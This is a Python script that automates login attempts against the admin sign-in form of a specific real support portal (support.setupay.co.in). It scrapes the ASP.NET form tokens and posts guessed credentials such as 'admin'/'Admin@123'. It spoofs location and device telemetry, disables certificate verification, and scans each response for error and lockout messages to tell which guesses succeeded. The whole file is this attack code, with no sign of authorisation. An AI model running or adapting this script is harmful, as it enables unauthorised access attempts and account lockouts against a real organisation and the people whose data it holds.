import requests,re,sys,json
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SUP="https://support.setupay.co.in/"

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h)
    return m.group(1) if m else ""

def one(u,p,telemetry=True,show=True):
    s=requests.Session()
    s.headers.update({"User-Agent":UA,"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"})
    h=s.get(SUP,verify=False,timeout=25).text
    data={"__EVENTTARGET":"btnLogin","__EVENTARGUMENT":"","__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"txtloginid":u,"txtpassword":p,"spRemember":"on","btnLogin":"Sign In"}
    if telemetry:
        data.update({"hdnLatitude":"28.6139","hdnLongitude":"77.2090","hdnAccuracy":"10","hdnGeoStatus":"granted","hdnDeviceInfo":UA,"hdnTimeZone":"Asia/Kolkata","hdnScreen":"1920x1080"})
    r=s.post(SUP,data=data,verify=False,timeout=25)
    print("===== u="+u+" p="+p+" tel="+str(telemetry))
    print("status="+str(r.status_code)+" url="+r.url+" len="+str(len(r.text))+" hist="+str([x.status_code for x in r.history]))
    print("setcookie="+str([c.name for c in s.cookies]))
    for pat in ["Invalid","invalid","incorrect","Incorrect","locked","Locked","spAlertText","is-invalid","error","Error","Location","required"]:
        idxs=[m.start() for m in re.finditer(pat,r.text)]
        if idxs:
            for i in idxs[:2]:
                sn=r.text[max(0,i-120):i+180].replace("\n"," ")
                print("HIT["+pat+"]: "+sn)
    if show:
        t=re.sub(r"<script.*?</script>"," ",r.text,flags=re.S|re.I)
        t=re.sub(r"<[^>]+>"," ",t);t=re.sub(r"\s+"," ",t)
        print("TEXTTAIL="+t[-700:])

if __name__=="__main__":
    one("admin","Admin@123",True)
    one("admin","WrongPass!!",True)
    one("admin","Admin@123",False)
